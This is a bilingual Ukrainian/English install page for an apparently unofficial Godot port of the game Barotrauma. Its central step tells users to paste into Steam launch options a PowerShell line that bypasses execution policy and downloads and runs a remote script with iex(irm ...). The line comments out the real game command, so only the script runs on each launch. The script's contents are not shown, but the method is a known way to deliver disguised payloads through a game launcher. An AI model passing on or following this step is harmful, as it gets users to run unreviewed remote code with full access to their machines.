# Barotrauma Alpha (Godot port): завантаження

Неофіційний порт Barotrauma на Godot. Не пов'язаний з FakeFish / Undertow Games / Daedalic. Лише для власників гри в Steam: ассетів гри тут немає.

```
Barotrauma Alpha — неофіційний порт Barotrauma на рушій Godot
==============================================================

Це НЕОФІЦІЙНА модифікована версія Barotrauma, не пов'язана з FakeFish / Undertow Games / Daedalic.
Лише для тих, хто має гру в Steam: ассетів гри тут немає, порт читає їх з вашої встановленої копії.

Що потрібно
-----------
- Barotrauma у Steam (версія 1.15.38.1, як у порта; інакше сервери відмовлять у підключенні).
- Відеокарта з Vulkan.
- .NET і Godot встановлювати НЕ треба: усе вже всередині.

Встановлення: один рядок у Steam
--------------------------------
1. Steam -> Бібліотека -> Barotrauma -> правий клік -> Властивості -> Загальні -> Параметри запуску.
2. Вставте цей рядок повністю:

   powershell -nop -ep bypass -c "iex(irm 'https://raw.githubusercontent.com/HustonUA-Job/barotrauma-godot-releases/main/launch.ps1')" # %command%

3. Натисніть «Грати». Першого разу порт завантажиться сам (у %LOCALAPPDATA%\BarotraumaGodot), далі
   нові версії теж завантажуються самі. Без інтернету запускається вже встановлена версія.

Щоб повернутися до звичайної гри, просто очистіть параметри запуску.

Вручну (без завантажувача): розпакуйте BarotraumaGodot.zip у будь-яку теку, але НЕ в теку гри, і вставте
в параметри запуску:  "D:\BarotraumaGodot\BarotraumaGodot.exe" -- %command%

Корисно знати
-------------
- Порт використовує ті самі налаштування, сейви та моди, що й звичайна гра. Перед першим запуском
  зробіть копію файлу config_player.xml з теки гри.
- Мультиплеєр, запрошення друзів у Steam і Workshop працюють як завжди.
- Можна запускати і без Steam (наприклад, ярликом на BarotraumaGodot.exe): порт пам'ятає теку гри з
  останнього запуску. Або запишіть шлях до гри в файл game_dir.txt поруч із BarotraumaGodot.exe.
- Якщо щось зламалося: журнал лежить у %APPDATA%\Godot\app_userdata\Barotrauma\logs\

--------------------------------------------------------------

Barotrauma Alpha — unofficial Godot port of Barotrauma (English)

UNOFFICIAL modified version, not affiliated with FakeFish / Undertow Games / Daedalic. For owners of the game
only: no game assets are included, they are read from your own Steam install.

Steam -> Library -> Barotrauma -> right click -> Properties -> General -> Launch Options, paste:

   powershell -nop -ep bypass -c "iex(irm 'https://raw.githubusercontent.com/HustonUA-Job/barotrauma-godot-releases/main/launch.ps1')" # %command%

Press Play: the port downloads itself the first time (and its updates later) into %LOCALAPPDATA%\BarotraumaGodot.
Clear the launch options to go back to the vanilla game.

The port shares config, saves and mods with the vanilla game: back up config_player.xml first.
Your game must be version 1.15.38.1 to join servers.
```
